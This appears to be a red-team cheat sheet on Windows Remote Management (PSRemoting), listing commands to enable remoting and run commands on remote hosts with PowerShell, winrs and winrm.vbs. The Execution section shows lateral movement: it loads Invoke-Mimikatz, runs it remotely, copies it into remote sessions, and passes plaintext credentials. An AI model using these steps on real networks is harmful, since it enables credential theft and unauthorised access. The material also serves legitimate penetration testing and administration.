# WinRM (PSRemoting)

Windows Remote Management (WinRM) is a Microsoft implementation of the WS-Management Protocol. It basically uses WMI over HTTP(S) over 5985/TCP and 5986/TCP.  
WinRM requires listeners on the client and server to process requests.

- [TL&DR](#WinRM(PSRemoting)-TL&DR)
- [Enable PSRemoting](#WinRM(PSRemoting)-EnablePSRemoting)
  - [Server](#WinRM(PSRemoting)-Server)
  - [Client](#WinRM(PSRemoting)-Client)
  - [Allow PSRemoting to non-administrators](#WinRM(PSRemoting)-AllowPSRemotingtonon-administrators)
- [Execution](#WinRM(PSRemoting)-Execution)
  - [PowerShell](#WinRM(PSRemoting)-PowerShell)
  - [winrs](#WinRM(PSRemoting)-winrs)
- [References](#WinRM(PSRemoting)-References)

# TL&DR

```
# winrs Example
winrs -r:REMOTE -u:DOMAIN\USER -p:PASSWORD notepad.exe

Invoke-Command -Credential $credential -ComputerName COMPUTER\_NAME -Command { whoami }
invoke-command -ComputerName dazzle -Credential "superdomain\administrator" -ScriptBlock { whoami }

# Powershell Example avoiding double-hop problem with -EnableNetworkAccess
Enter-PSSession –ComputerName REMOTE –Credential DOMAIN\USER –EnableNetworkAccess

# WinRM.vbs Available by default
cscript \\nologo "C:\windows\system32\winrm.vbs" invoke create wmicimv2\win32_process @{CommandLine="notepad.exe"} -r:IPADDRESS
```

# Enable PSRemoting

## Server

```
Enable-PSremoting -force
winrm quickconfig
```

## Client

```
winrm quickconfig
Set-Item -Path WSMan:\localhost\Client\TrustedHosts -Value "Computer1,Computer2"
```

## Allow PSRemoting to non-administrators

```
Set-PSSessionConfiguration Microsoft.PowerShell -ShowSecurityDescriptorUI
```

By default, only administrators can connect via PowerShell remoting. If you want to enable PowerShell remoting for a single non-administrator, you can add the user account to the local Remote Management Users group.

![](cbbaf006151d9cdbe96412ca1505230ec556bdf0891a2d5af8025665d03a30cd)

# `Execution`

## `PowerShell`

Use **`$session = new-pssession`** to make the session stateful

```
# Create credential to run as another user (if needed, not needed with PTT)
# Leave out -Credential $Cred in the below commands if not used
$SecPassword = ConvertTo-SecureString 'thePassword' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('CORP\username', $SecPassword)

# Run a command remotely (can be used one-to-many!)
Invoke-Command -Credential $Cred -ComputerName $computer -ScriptBlock {whoami; hostname}

# Launch a session as another user (prompt for password)
Enter-PsSession -Credential $Cred -ComputerName $computer -Credential dcorp\Administrator

Invoke-Command -ScriptBlock{whoami;hostname} -ComputerName commando
Invoke-Command -FilePath c:\tools\invoke-encode.ps1 -ComputerName commando

# Invoke actual commands
. .\Invoke-Mimikatz.ps1
Invoke-Command -ScriptBlock ${function:Invoke-Mimikatz} -ComputerName commando

# Create a persistent session (will remember variables etc.), load a script into said session, and enter a remote session prompt
$sess = New-PsSession -Credential $Cred
Invoke-Command -Session $sess -FilePath c:\path\to\file.ps1
Enter-PsSession -Session $sess

# Copy files to or from an active PowerShell remoting session
Copy-Item -Path .\Invoke-Mimikatz.ps1 -ToSession $sess2 -Destination "C:\Users\dbprodadmin\documents\"
```

## winrs

Windows Remote Shell (WinRS) is a command line tool that is part of Windows 2008 and later. If WinRM is enabled this utility can be used to execute commands on a host remotely.

The **cmd** argument will establish a new shell over command prompt.

![](https://pentestlab.files.wordpress.com/2018/05/winrs-cmd.png?w=760)

Alternatively instead of a shell command prompt commands can be executed in order to perform a silent recon on the target.

```
winrs -r:http://WIN-2NE38K15TGH/wsman "net localgroup administrators"
```

![](https://pentestlab.files.wordpress.com/2018/05/winrs-command-execution.png?w=760)

# References

```

```

<https://github.com/Hackplayers/evil-winrm>

<https://github.com/rapid7/metasploit-framework/blob/master/documentation/modules/auxiliary/scanner/winrm/winrm_cmd.md>

<https://bohops.com/2020/05/12/ws-management-com-another-approach-for-winrm-lateral-movement/>

<https://github.com/bohops/WSMan-WinRM>